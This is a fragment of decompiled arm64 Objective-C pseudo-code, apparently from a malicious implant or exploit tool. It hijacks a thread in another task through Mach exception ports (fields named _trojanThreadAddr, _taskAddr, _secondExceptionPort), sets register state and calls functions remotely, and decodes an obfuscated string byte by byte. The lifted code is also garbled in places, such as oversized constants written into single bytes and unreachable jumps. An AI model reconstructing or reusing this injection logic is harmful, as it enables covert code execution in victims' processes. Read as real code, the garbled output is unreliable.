    id r_c40 = objc_msgSend(0x41, ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) << 0x3);  /* 0x1013c0c40 */
    uint64_t t_c4c = sub_10100cb8c(*(uint64_t *)(frame + 0x1b8), (*(uint64_t *)(frame + 0x1b8)) + 0x40, *(uint64_t *)(0x41 + 0xe68), (*(uint64_t *)(frame + 0x1b8)) + 0x40, pL6rY9nF4k, (pL6rY9nF4k > 0x2710 ? pL6rY9nF4k : 0x2710));  /* 0x1013c0c4c */
    *(uint64_t *)(frame + 0x3bc) = ((*(uint32_t *)(frame + 0x194)) < 0x0 ? 0 : t_c4c);  /* 0x1013c0c64 */
    goto *(dispatch_101fa4b30[((*(uint32_t *)(frame + 0x194)) < 0x0 ? 0 : t_c4c)]);  /* table 101fa4b30, 64 entries; first: 0x1013c0c78, 0x1013c0d18, 0x1013c0d48, 0x1013c0e08, 0x1013c0dcc, 0x1013c0e04 ... */  /* 0x1013c0c74 */
    goto L_1013c11c8;  /* 0x1013c0c78 */
L_1013c0c7c:;
    uint64_t t_c84 = sub_1013bbf58(*(uint64_t *)((*(uint64_t *)(frame + 0x1b8)) + 0x138), (*(uint64_t *)(frame + 0x1b8)) + 0x40, *(uint64_t *)(0x41 + 0xe68), (*(uint64_t *)(frame + 0x1b8)) + 0x40, pL6rY9nF4k, (pL6rY9nF4k > 0x2710 ? pL6rY9nF4k : 0x2710));  /* 0x1013c0c84 */
L_1013c0ca4:;
    id r_cbc = objc_msgSend(0x41, ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) << 0x3);  /* 0x1013c0cbc */
    uint64_t t_cc4 = (uint64_t)_objc_retainAutoreleasedReturnValue(r_cbc);  /* 0x1013c0cc4 */
    id r_cd8 = objc_msgSend(t_cc4, t_ac0);  /* 0x1013c0cd8 */
    _objc_release(t_cc4);  /* 0x1013c0ce4 */
    *(uint64_t *)(frame + 0x3cc) = (0x9 == (*(uint64_t *)(frame + 0x1b8)) ? 1 : 0);  /* 0x1013c0cfc */
    if ((0x9 == (*(uint64_t *)(frame + 0x1b8)) ) goto L_1013bcce8;  /* 0x1013c0d10 */
    goto L_1013bcce0;  /* 0x1013c0d10 */
    goto L_1013c0ca4;  /* 0x1013c0d14 */
L_1013c0d18:;
    uint64_t t_d30 = sub_10100cb50(((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0), t_ac0, functionName, 0x0, pL6rY9nF4k, (pL6rY9nF4k > 0x2710 ? pL6rY9nF4k : 0x2710));  /* 0x1013c0d30 */
    *(uint64_t *)(frame + 0x3ac) = t_d30;  /* 0x1013c0d34 */
    goto *(dispatch_101fa4b30[t_d30]);  /* table 101fa4b30, 64 entries; first: 0x1013c0c78, 0x1013c0d18, 0x1013c0d48, 0x1013c0e08, 0x1013c0dcc, 0x1013c0e04 ... */  /* 0x1013c0d44 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x110 + -0x10) = (args == 0x0 ? 0x101f9ff7a : args);  /* 0x1013c0d78 */
    [0x4008000000000214 stringWithFormat:0x101fa0120];  /* 0x1013c0d84 */
    uint64_t t_d8c = (uint64_t)_objc_retainAutoreleasedReturnValue(0);  /* 0x1013c0d8c */
    id r_da8 = [0x41 setLastError:t_d8c];  /* 0x1013c0da8 */
    _objc_release(t_d8c);  /* 0x1013c0db0 */
    *(uint64_t *)(frame + 0x3ac) = ((*(uint32_t *)(0x41 + 0x14)) == ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ? 1 : 0);  /* 0x1013c0db8 */
    uint64_t v8_dc0 = dispatch_table_101fa4b40[((*(uint32_t *)(0x41 + 0x14)) == ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ? 1 : 0)];  /* 0x1013c0dc0 */
    goto *(v8_dc0);  /* unresolved indirect jump */  /* 0x1013c0dc8 */
    *(uint64_t *)(frame + 0x39c) = *(uint8_t *)(0x41 + 0x10);  /* 0x1013c0dd4 */
    goto *(dispatch_101fa4b50[*(uint8_t *)(0x41 + 0x10)]);  /* table 101fa4b50, 64 entries; first: 0x1013c0dcc, 0x1013c0e04, 0x1013c0e04, 0x1013c0de8, 0x1013c112c, 0x1013c0e04 ... */  /* 0x1013c0de4 */
    *(uint64_t *)(frame + 0x38c) = *(uint8_t *)(0x41 + 0x12);  /* 0x1013c0df0 */
    goto *(dispatch_101fa4b60[*(uint8_t *)(0x41 + 0x12)]);  /* table 101fa4b60, 64 entries; first: 0x1013c0e04, 0x1013c0de8, 0x1013c112c, 0x1013c0e04, 0x1013c0e3c, 0x1013c0e78 ... */  /* 0x1013c0e00 */
    goto L_1013c11c8;  /* 0x1013c0e04 */
L_1013c0e08:;
    uint64_t t_e0c = sub_1013bbf58(*(uint64_t *)(t_ac0 + 0x140), @selector(setLastError:), t_d8c, 0x0, pL6rY9nF4k, (pL6rY9nF4k > 0x2710 ? pL6rY9nF4k : 0x2710));  /* 0x1013c0e0c */
    uint64_t t_e18 = sub_1013bbf58(*(uint64_t *)(t_ac0 + 0x130), @selector(setLastError:), t_d8c, 0x0, pL6rY9nF4k, (pL6rY9nF4k > 0x2710 ? pL6rY9nF4k : 0x2710));  /* 0x1013c0e18 */
    *(uint64_t *)(frame + 0x36c) = (t_e0c == (frame + 0x0) ? 1 : 0);  /* 0x1013c0e28 */
    if ((t_e0c == (frame + 0x0) ) goto L_1013bcce8;  /* 0x1013c0e38 */
    goto L_1013bcce0;  /* 0x1013c0e38 */
    uint64_t t_e44 = sub_1013bbf58(0x9, @selector(setLastError:), t_d8c, 0x0, pL6rY9nF4k, (pL6rY9nF4k > 0x2710 ? pL6rY9nF4k : 0x2710));  /* 0x1013c0e44 */
    *(uint64_t *)(frame + 0x2dc) = (t_e0c == t_e44 ? 1 : 0);  /* 0x1013c0e50 */
    if ((t_e0c == t_e44 ) goto L_1013bcce8;  /* 0x1013c0e60 */
    goto L_1013bcce0;  /* 0x1013c0e60 */
    uint64_t t_e68 = sub_1013bbf58(0x9, @selector(setLastError:), t_d8c, 0x0, pL6rY9nF4k, (pL6rY9nF4k > 0x2710 ? pL6rY9nF4k : 0x2710));  /* 0x1013c0e68 */
    goto L_1013c0ebc;  /* 0x1013c0e74 */
L_1013c0e78:;
    *(uint64_t *)(frame + 0x35c) = (functionName == ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ? 1 : 0);  /* 0x1013c0e84 */
    if ((functionName == ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ) goto L_1013c0e78;  /* 0x1013c0e94 */
    goto L_1013c0e3c;  /* 0x1013c0e94 */
    *(uint64_t *)(frame + 0x34c) = *(uint8_t *)(0x41 + 0x10);  /* 0x1013c0e9c */
    goto *(dispatch_101fa4b90[*(uint8_t *)(0x41 + 0x10)]);  /* table 101fa4b90, 64 entries; first: 0x1013c0e98, 0x1013c100c, 0x1013c0eb0, 0x1013c1038, 0x1013c102c, 0x1013c1140 ... */  /* 0x1013c0eac */
    uint64_t t_eb0 = sub_1013bdf3c(t_e68, @selector(setLastError:), t_d8c, 0x0, pL6rY9nF4k, (pL6rY9nF4k > 0x2710 ? pL6rY9nF4k : 0x2710));  /* 0x1013c0eb0 */
    goto L_1013c102c;  /* 0x1013c0eb4 */
L_1013c0eb8:;
L_1013c0ebc:;
    uint64_t t_ebc = sub_1013bdf3c(t_eb0, @selector(setLastError:), t_d8c, 0x0, pL6rY9nF4k, (pL6rY9nF4k > 0x2710 ? pL6rY9nF4k : 0x2710));  /* 0x1013c0ebc */
    /* 0x1013c0ecc: ccmp w8, w23, #0, ne */
    *(uint64_t *)(frame + 0x2bc) = 0;  /* 0x1013c0ed4 */
    goto L_1013bcce0;  /* dispatch[0] */  /* 0x1013c0ee4 */
    uint64_t t_ef4 = (uint64_t)_strcmp(0x101fa2ae0, 0x101fa0075);  /* 0x1013c0ef4 */
    /* 0x1013c0f04: ccmp x21, x8, #4, eq */
    *(uint64_t *)(frame + 0x2ac) = (t_ef4 == 0x0 ? 1 : 0);  /* 0x1013c0f0c */
    if ((t_ef4 == 0x0 ) goto L_1013c0ee8;  /* 0x1013c0f1c */
    goto L_1013c0fdc;  /* 0x1013c0f1c */
    uint64_t t_f24 = sub_1013bbf58(0x9, 0x101fa0075, t_d8c, 0x0, pL6rY9nF4k, (pL6rY9nF4k > 0x2710 ? pL6rY9nF4k : 0x2710));  /* 0x1013c0f24 */
    *(uint64_t *)(frame + 0x29c) = 0x0 csinc 0;  /* 0x1013c0f30 */
    goto *(dispatch_101fa4be0[0x0 csinc 0]);  /* table 101fa4be0, 64 entries; first: 0x1013c0f20, 0x1013c0fdc, 0x1013c0ff0, 0x1013c0f44, 0x1013c0ff0, 0x1013c0f44 ... */  /* 0x1013c0f40 */
    uint64_t t_f50 = sub_1013bdf3c(t_f24, 0x101fa0075, t_d8c, 0x0, pL6rY9nF4k, (pL6rY9nF4k > 0x2710 ? pL6rY9nF4k : 0x2710));  /* 0x1013c0f50 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x110 + -0x10) = *(uint64_t *)(t_ac0 + 0x140);  /* 0x1013c0f6c */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x110 + -0x8) = *(uint64_t *)(t_ac0 + 0x130);  /* 0x1013c0f6c */
    [0x4008000000000214 stringWithFormat:0x101fa0160];  /* 0x1013c0f78 */
    uint64_t t_f80 = (uint64_t)_objc_retainAutoreleasedReturnValue(0);  /* 0x1013c0f80 */
    id r_f9c = [0x41 setLastError:t_f80];  /* 0x1013c0f9c */
    _objc_release(t_f80);  /* 0x1013c0fa4 */
    *(uint64_t *)(frame + 0x28c) = (functionName == ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ? 1 : 0);  /* 0x1013c0fa8 */
    if ((functionName == ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ) goto L_1013c0f44;  /* 0x1013c0fb8 */
    goto L_1013c0ff0;  /* 0x1013c0fb8 */
    *(uint64_t *)(frame + 0x27c) = *(uint8_t *)(0x41 + 0x10);  /* 0x1013c0fc0 */
    goto *(dispatch_101fa4c10[*(uint8_t *)(0x41 + 0x10)]);  /* table 101fa4c10, 64 entries; first: 0x1013c0fbc, 0x1013c10ac, 0x1013c0fd4, 0x1013c1094, 0x1013c112c, 0x1013c10cc ... */  /* 0x1013c0fd0 */
    uint64_t t_fd4 = sub_1013bdf3c(0, @selector(setLastError:), t_f80, 0x0, pL6rY9nF4k, (pL6rY9nF4k > 0x2710 ? pL6rY9nF4k : 0x2710));  /* 0x1013c0fd4 */
    goto L_1013c112c;  /* 0x1013c0fd8 */
L_1013c0fdc:;
    *(uint64_t *)(frame + 0x29c) = (functionName == ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ? 1 : 0);  /* 0x1013c0fdc */
    if ((functionName == ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ) goto L_1013c0f44;  /* 0x1013c0fec */
    goto L_1013c0ff0;  /* 0x1013c0fec */
    uint64_t t_ffc = sub_10100cb8c(t_ac0, t_ac0 + 0x40, t_f80, 0x0, pL6rY9nF4k, (pL6rY9nF4k > 0x2710 ? pL6rY9nF4k : 0x2710));  /* 0x1013c0ffc */
    goto L_1013c11c8;  /* 0x1013c1008 */
L_1013c100c:;
    uint64_t t_100c = sub_1013bdf3c((t_ffc != 0x0 ? (functionName == ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ? 1 : 0) : 0), t_ac0 + 0x40, t_f80, 0x0, pL6rY9nF4k, (pL6rY9nF4k > 0x2710 ? pL6rY9nF4k : 0x2710));  /* 0x1013c100c */
    uint64_t v8_1014 = ((functionName == ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ? 1 : 0) != ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ? 0 : t_100c);  /* 0x1013c1014 */
    *(uint64_t *)(frame + 0x32c) = v8_1014;  /* 0x1013c1018 */
    goto *(dispatch_101fa2ae0[v8_1014]);  /* table 101fa2ae0, 64 entries; first: 0x1013bcce0, 0x1013bcce8, 0x1013bce3c, 0x1013bcf64, 0x1013bcfbc, 0x1013bcff0 ... */  /* 0x1013c1028 */
L_1013c102c:;
    goto L_1013c115c;  /* 0x1013c1034 */
L_1013c1038:;
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x110 + 0x8) = *(uint64_t *)(t_ac0 + 0x140);  /* 0x1013c1050 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x110) = 0x101fa2ae0;  /* 0x1013c1058 */
    [0x4008000000000214 stringWithFormat:0x101fa0140];  /* 0x1013c1064 */
    uint64_t t_106c = (uint64_t)_objc_retainAutoreleasedReturnValue(0);  /* 0x1013c106c */
    id r_1088 = [0x41 setLastError:t_106c];  /* 0x1013c1088 */
    _objc_release(t_106c);  /* 0x1013c1090 */
    [0x41 hR9kD3pT6n:t_ac0];  /* 0x1013c10a4 */
    goto L_1013c112c;  /* 0x1013c10a8 */
L_1013c10ac:;
    uint64_t t_10ac = sub_1013bdf3c(0, @selector(hR9kD3pT6n:), t_ac0, 0x0, pL6rY9nF4k, (pL6rY9nF4k > 0x2710 ? pL6rY9nF4k : 0x2710));  /* 0x1013c10ac */
    *(uint64_t *)(frame + 0x24c) = (functionName != ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ? 0 : t_10ac);  /* 0x1013c10b8 */
    goto *(dispatch_101fa4c20[(functionName != ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ? 0 : t_10ac)]);  /* table 101fa4c20, 64 entries; first: 0x1013c0fd4, 0x1013c1094, 0x1013c112c, 0x1013c10cc, 0x1013c112c, 0x1013c10e4 ... */  /* 0x1013c10c8 */
    *(uint64_t *)(frame + 0x23c) = *(uint8_t *)(0x41 + 0x170);  /* 0x1013c10d0 */
    goto *(*(uint64_t *)((*(uint64_t *)(frame + 0x240)) + *(uint8_t *)(0x41 + 0x170)));  /* unresolved indirect jump */  /* 0x1013c10e0 */
    _memcpy((functionName == ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ? 1 : 0), 0xa1, 0x110);  /* 0x1013c10f4 */
    *(uint64_t *)((functionName == ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ? 1 : 0) + 0x10c) = *(uint32_t *)(t_ac0 + 0x14c);  /* 0x1013c10fc */
    id r_1118 = objc_msgSend(0x41, ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) << 0x3);  /* 0x1013c1118 */
    uint64_t t_1124 = sub_10100cb8c(t_ac0, (functionName == ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ? 1 : 0), *(uint64_t *)(0x41 + 0xe68), (functionName == ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ? 1 : 0), *(uint64_t *)((functionName == ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ? 1 : 0) + 0x100), *(uint64_t *)((functionName == ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) ? 1 : 0) + 0xf0));  /* 0x1013c1124 */
    *(uint8_t *)(0x41 + 0x170) = 0;  /* 0x1013c1128 */
L_1013c112c:;
    [0x41 zN6cJ2wR8h:*(uint64_t *)(0x41 + 0xe68)];  /* 0x1013c1138 */
    goto L_1013c11c4;  /* 0x1013c113c */
L_1013c1140:;
    id r_1158 = objc_msgSend(0x41, ((*(uint32_t *)(0x41 + 0x14)) == exceptionPort ? 1 : 0) << 0x3);  /* 0x1013c1158 */
L_1013c115c:;
    uint64_t t_1164 = sub_10100cb8c(t_ac0, t_ac0 + 0x40, *(uint64_t *)(0x41 + 0xe68), t_ac0 + 0x40, 0x9, 0x9);  /* 0x1013c1164 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x110 + 0x8) = *(uint64_t *)(t_ac0 + 0x140);  /* 0x1013c1180 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x110) = 0x101fa2ae0;  /* 0x1013c1188 */
    [0x4008000000000214 stringWithFormat:0x101fa0140];  /* 0x1013c1194 */
    uint64_t t_119c = (uint64_t)_objc_retainAutoreleasedReturnValue(0);  /* 0x1013c119c */
    id r_11b8 = [0x41 setLastError:t_119c];  /* 0x1013c11b8 */
    _objc_release(t_119c);  /* 0x1013c11c0 */
L_1013c11c4:;
L_1013c11c8:;
    return 0x0;  /* 0x1013c11e4 */
}

- (BOOL)bL3tY7qP5m:(id /* block */)bL3tY7qP5m
{
    uint8_t frame[0xc0];
    uint64_t r_1574;
    uint64_t r_15c8;
    uint64_t r_1678;
    uint64_t r_16b8;
    uint64_t t_1550;
    uint64_t t_1584;
    uint64_t t_15dc;
    uint64_t t_1604;
    uint64_t t_1610;
    uint64_t t_1638;
    uint64_t t_1658;
    uint64_t t_1684;
L_1013c11e8:;
    *(uint64_t *)(frame + 0xa8) = *(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8));  /* 0x1013c121c */
    *(uint64_t *)(frame + 0xa0) = 0x101fa4c50;  /* 0x1013c1230 */
    *(uint64_t *)(frame + 0x9c) = ((*(uint32_t *)(0x102083f08)) == 0x0 ? 1 : 0);  /* 0x1013c1240 */
    *(uint64_t *)(frame + 0x90) = 0x101fa2ae0;  /* 0x1013c1254 */
    *(uint64_t *)(frame + 0x8c) = 0x97;  /* 0x1013c125c */
    *(uint64_t *)(frame + 0x80) = 0x101fa4c60;  /* 0x1013c1268 */
    *(uint64_t *)(frame + 0x70) = 0x101fa2ae0;  /* 0x1013c126c */
    *(uint64_t *)(frame + 0x6c) = 0x9d;  /* 0x1013c1274 */
    *(uint64_t *)(frame + 0x60) = 0x101fa4c70;  /* 0x1013c1280 */
    *(uint64_t *)(frame + 0x50) = 0x101fa4c80;  /* 0x1013c128c */
    *(uint64_t *)(frame + 0x40) = 0x101fa2ae0;  /* 0x1013c1290 */
    *(uint64_t *)(frame + 0x3c) = 0x9c;  /* 0x1013c1298 */
    *(uint64_t *)(frame + 0x30) = 0x101fa2ae0;  /* 0x1013c129c */
    *(uint64_t *)(frame + 0x2c) = 0x9d;  /* 0x1013c12a0 */
    if (((*(uint32_t *)(0x102083f08)) == 0x0 ) goto L_1013c12ac;  /* 0x1013c12a8 */
    goto L_1013c14e8;  /* 0x1013c12a8 */
    *(uint8_t *)(0x101fa01a0) = 0x67;  /* 0x1013c12cc */
    *(uint8_t *)(0x101fa01a0 + 0x1) = 0x69;  /* 0x1013c12d8 */
    *(uint8_t *)(0x101fa01a0 + 0x2) = 0x73;  /* 0x1013c12e8 */
    *(uint8_t *)(0x101fa01a0 + 0x3) = 0xf1;  /* 0x1013c1300 */
    *(uint8_t *)(0x101fa01a0 + 0x4) = 0x61;  /* 0x1013c130c */
    *(uint8_t *)(0x101fa01a0 + 0x5) = 0x81 | (0x4a & ~ 0xc1);  /* 0x1013c132c */
    *(uint8_t *)(0x101fa01a0 + 0x6) = 0x6b;  /* 0x1013c1344 */
    *(uint8_t *)(0x101fa01a0 + 0x7) = (0x24 & ~ 0xdf) | 0xdb ^ 0x93;  /* 0x1013c1368 */
    *(uint8_t *)(0x101fa01a0 + 0x8) = 0x80 | (0x3b & ~ 0x9b);  /* 0x1013c1388 */
    *(uint8_t *)(0x101fa01a0 + 0x9) = (0x79 & ~ 0x0) | 0x0 ^ 0x18;  /* 0x1013c13a8 */
    *(uint8_t *)(0x101fa01a0 + 0xa) = 0x44444473;  /* 0x1013c13b4 */
    *(uint8_t *)(0x101fa01a0 + 0xb) = 0x79;  /* 0x1013c13c4 */
    *(uint8_t *)(0x101fa01a0 + 0xc) = (0xd4 | ~ 0x45) & 0x6f;  /* 0x1013c13e0 */
    *(uint8_t *)(0x101fa01a0 + 0xd) = 0x63;  /* 0x1013c13ec */
    *(uint8_t *)(0x101fa01a0 + 0xe) = 0x7777775f;  /* 0x1013c13f8 */
    *(uint8_t *)(0x101fa01a0 + 0xf) = 0x61;  /* 0x1013c1408 */
    *(uint8_t *)(0x101fa01a0 + 0x10) = 0x7e;  /* 0x1013c141c */
    *(uint8_t *)(0x101fa01a0 + 0x11) = 0x222222e3;  /* 0x1013c1438 */
    *(uint8_t *)(0x101fa01a0 + 0x12) = (0xac & ~ 0xf3) | 0x53;  /* 0x1013c1454 */
    *(uint8_t *)(0x101fa01a0 + 0x13) = 0x99999977;  /* 0x1013c1460 */
    *(uint8_t *)(0x101fa01a0 + 0x14) = 0x63;  /* 0x1013c1478 */
    *(uint8_t *)(0x101fa01a0 + 0x15) = 0xfffffffffffffff9;  /* 0x1013c148c */
    *(uint8_t *)(0x101fa01a0 + 0x16) = 0x44444474;  /* 0x1013c14a4 */
    *(uint8_t *)(0x101fa01a0 + 0x17) = (0x54 & ~ 0xb) | 0xb;  /* 0x1013c14b4 */
    *(uint8_t *)(0x101fa01a0 + 0x18) = 0x66;  /* 0x1013c14d4 */
    *(uint8_t *)(0x101fa01a0 + 0x19) = (0x2 & ~ 0xa3) | 0xa1 ^ 0xa1;  /* 0x1013c14e4 */
    *(uint64_t *)(0x102083f08) = 0x1;  /* 0x1013c14ec */
    _objc_retain(bL3tY7qP5m);  /* 0x1013c1504 */
    *(uint64_t *)(frame + 0x7c) = self->_creatingExtraThread;  /* 0x1013c150c */
    goto *(dispatch_101fa4c60[self->_creatingExtraThread]);  /* table 101fa4c60, 64 entries; first: 0x1013c1520, 0x1013c1538, 0x1013c16a0, 0x1013c15f8, 0x1013c16a0, 0x1013c16a4 ... */  /* 0x1013c151c */
    /* indirect call through *(uint64_t *)(bL3tY7qP5m + 0x10) */  /* 0x1013c152c */
    goto L_1013c16c4;  /* 0x1013c1534 */
L_1013c1538:;
    uint64_t t_1550 = sub_1013e5c94((*(uint32_t *)(0x1020f8870)) + (self->_taskAddr), a1, bL3tY7qP5m, a3, a4, a5);  /* 0x1013c1550 */
    self->_trojanThreadAddr = t_1550;  /* 0x1013c1558 */
    id r_1574 = objc_msgSend(self, x22);  /* 0x1013c1574 */
    uint64_t t_1584 = sub_1013bc880(self->_trojanThreadAddr, 0x301, 0x0, t_1550, 0x0, a5);  /* 0x1013c1584 */
    *(uint64_t *)(frame + 0x0) = *(uint64_t *)(0x101930000 + 0xed0);  /* 0x1013c1590 */
    *(uint64_t *)(frame + 0x8) = 0;  /* 0x1013c1590 */
    *(uint64_t *)(frame + 0x10) = t_1584;  /* 0x1013c1594 */
    id r_15c8 = [self uC8rV4kN2s:-1 functionName:0x101fa01a0 functionPointer:*(uint64_t *)(0x101930000 + 0xf08) args:frame + 0x0 argCount:0x3];  /* 0x1013c15c8 */
    uint64_t t_15dc = sub_10100cb50(self->_secondExceptionPort, (frame + 0x0) - 0x160, 0x1388, 0x0, *(uint64_t *)(0x101930000 + 0xf08), frame + 0x0);  /* 0x1013c15dc */
    *(uint64_t *)(frame + 0x5c) = t_15dc;  /* 0x1013c15e4 */
    goto *(dispatch_101fa4c70[t_15dc]);  /* table 101fa4c70, 64 entries; first: 0x1013c16a0, 0x1013c15f8, 0x1013c16a0, 0x1013c16a4, 0x1013c17e0, 0x1013c1788 ... */  /* 0x1013c15f4 */
    uint64_t t_1604 = (uint64_t)_memcpy(self + 0x60, (frame + 0x0) - 0x160 + 0x40, 0x110);  /* 0x1013c1604 */
    uint64_t t_1610 = sub_10100cb8c((frame + 0x0) - 0x160, (frame + 0x0) - 0x160 + 0x40, 0x110, 0x0, *(uint64_t *)(0x101930000 + 0xf08), frame + 0x0);  /* 0x1013c1610 */
    /* indirect call through *(uint64_t *)(bL3tY7qP5m + 0x10) */  /* 0x1013c1620 */
    uint64_t t_1638 = sub_10100cb50(self->_secondExceptionPort, (frame + 0x0) - 0x160, 0x1, 0x0, *(uint64_t *)(0x101930000 + 0xf08), frame + 0x0);  /* 0x1013c1638 */
    *(uint64_t *)(self + 0x16c) = *(uint32_t *)((frame + 0x0) - 0x160 + 0x14c);  /* 0x1013c1640 */
    uint64_t t_1658 = sub_1013bbf58(*(uint64_t *)(0x101930000 + 0xf28), (frame + 0x0) - 0x160, 0x1, 0x0, *(uint64_t *)(0x101930000 + 0xf08), frame + 0x0);  /* 0x1013c1658 */
    id r_1678 = [self mN4xK7pD9s:0x0 withState:self + 0x60 pc:t_1658 lr:*(uint64_t *)(self + 0x150)];  /* 0x1013c1678 */
    uint64_t t_1684 = sub_10100cb8c((frame + 0x0) - 0x160, self + 0x60, 0x0, self + 0x60, t_1658, *(uint64_t *)(self + 0x150));  /* 0x1013c1684 */
    *(uint64_t *)(frame + 0x4c) = t_1684;  /* 0x1013c168c */
    goto *(dispatch_101fa4c80[t_1684]);  /* table 101fa4c80, 64 entries; first: 0x1013c16a0, 0x1013c16a4, 0x1013c17e0, 0x1013c1788, 0x1013c17e0, 0x1013c17d8 ... */  /* 0x1013c169c */
    goto L_1013c16c4;  /* 0x1013c16a0 */
L_1013c16a4:;
    id r_16b8 = objc_msgSend(self, x22);  /* 0x1013c16b8 */
L_1013c16c4:;
    _objc_release(bL3tY7qP5m);  /* 0x1013c16c8 */
    if ((*(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8))) != (*(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8)))) goto L_1013c1704;  /* 0x1013c16e0 */
L_1013c16e4:;
    return bL3tY7qP5m;  /* 0x1013c1700 */
L_1013c1704:;
    ___stack_chk_fail(bL3tY7qP5m, x22, 0x0);  /* 0x1013c1704 */
}

- (BOOL)wQ2mV7cJ5x:(void *)wQ2mV7cJ5x
{
    uint8_t frame[0x1c0];
    uint64_t r_17ac;
    uint64_t t_1748;
    uint64_t t_17b8;
L_1013c1708:;
    *(uint64_t *)(frame + 0x184) = 0x101fa4c90;  /* 0x1013c1734 */
    uint64_t t_1748 = sub_10100cb50(self->_firstExceptionPort, frame + 0x1c, 0x1388, 0x0, a4, a5);  /* 0x1013c1748 */
    *(uint64_t *)(frame + 0x180) = t_1748;  /* 0x1013c1754 */
    *(uint64_t *)(frame + 0x14) = 0x101fa4ca0;  /* 0x1013c1768 */
    *(uint64_t *)(frame + 0x4) = 0x101fa2ae0;  /* 0x1013c1774 */
    *(uint64_t *)(frame + 0x0) = 0xa0;  /* 0x1013c177c */
    goto *(dispatch_101fa4c90[t_1748]);  /* table 101fa4c90, 64 entries; first: 0x1013c17e0, 0x1013c1788, 0x1013c17e0, 0x1013c17d8, 0x1013c1914, 0x1013c193c ... */  /* 0x1013c1784 */
    *(uint64_t *)(wQ2mV7cJ5x + 0x10c) = *(uint32_t *)(frame + 0x168);  /* 0x1013c178c */
    id r_17ac = [self mN4xK7pD9s:self->_trojanThreadAddr withState:wQ2mV7cJ5x pc:*(uint64_t *)(wQ2mV7cJ5x + 0x100) lr:*(uint64_t *)(wQ2mV7cJ5x + 0xf0)];  /* 0x1013c17ac */
    uint64_t t_17b8 = sub_10100cb8c(frame + 0x1c, wQ2mV7cJ5x, self->_trojanThreadAddr, wQ2mV7cJ5x, *(uint64_t *)(wQ2mV7cJ5x + 0x100), *(uint64_t *)(wQ2mV7cJ5x + 0xf0));  /* 0x1013c17b8 */
    *(uint64_t *)(frame + 0x10) = t_17b8;  /* 0x1013c17c4 */
    goto *(dispatch_101fa4ca0[t_17b8]);  /* table 101fa4ca0, 64 entries; first: 0x1013c17e0, 0x1013c17d8, 0x1013c1914, 0x1013c193c, 0x1013c2924, 0x1013c2b50 ... */  /* 0x1013c17d4 */
    self->_originalThreadNeedsRestore = 0;  /* 0x1013c17d8 */
    return 0x1;  /* 0x1013c17f0 */
}

- (BOOL)pS8mK4vN2q
{
    uint8_t frame[0x290];
    uint64_t r_2b10;
    uint64_t t_29e4;
    uint64_t t_2a48;
    uint64_t t_2a84;
    uint64_t t_2a90;
    uint64_t t_2a9c;
    uint64_t t_2af4;
    uint64_t t_2b7c;
L_1013c17f4:;
    *(uint64_t *)(frame + 0x270) = 0x101fa4cb0;  /* 0x1013c182c */
    *(uint64_t *)(frame + 0x26c) = ((*(uint32_t *)(0x102083f10)) == 0x0 ? 1 : 0);  /* 0x1013c184c */
    *(uint64_t *)(frame + 0x260) = 0x101fa2ae0;  /* 0x1013c1858 */
    *(uint64_t *)(frame + 0x25c) = 0xa2;  /* 0x1013c1860 */
    *(uint64_t *)(frame + 0x250) = 0x101fa4cc0;  /* 0x1013c186c */
    *(uint64_t *)(frame + 0x240) = 0x101fa4cd0;  /* 0x1013c1878 */
    *(uint64_t *)(frame + 0x230) = 0x101fa4ce0;  /* 0x1013c1884 */
    *(uint64_t *)(frame + 0x220) = 0x101fa4cf0;  /* 0x1013c1890 */
    *(uint64_t *)(frame + 0x210) = 0x101fa4d00;  /* 0x1013c189c */
    *(uint64_t *)(frame + 0x200) = 0x101fa4d10;  /* 0x1013c18a8 */
    *(uint64_t *)(frame + 0x1f0) = 0x101fa4d20;  /* 0x1013c18b4 */
    *(uint64_t *)(frame + 0x1e0) = 0x101fa4d30;  /* 0x1013c18c0 */
    *(uint64_t *)(frame + 0x1d0) = 0x101fa2ae0;  /* 0x1013c18c4 */
    *(uint64_t *)(frame + 0x1cc) = 0xb1;  /* 0x1013c18cc */
    *(uint64_t *)(frame + 0x1c0) = 0x101fa4d40;  /* 0x1013c18d8 */
    *(uint64_t *)(frame + 0x1b0) = 0x101fa2ae0;  /* 0x1013c18dc */
    *(uint64_t *)(frame + 0x1ac) = 0xb0;  /* 0x1013c18e4 */
    *(uint64_t *)(frame + 0x1a0) = 0x101fa4d50;  /* 0x1013c18f0 */
    *(uint64_t *)(frame + 0x190) = 0x101fa2ae0;  /* 0x1013c18f4 */
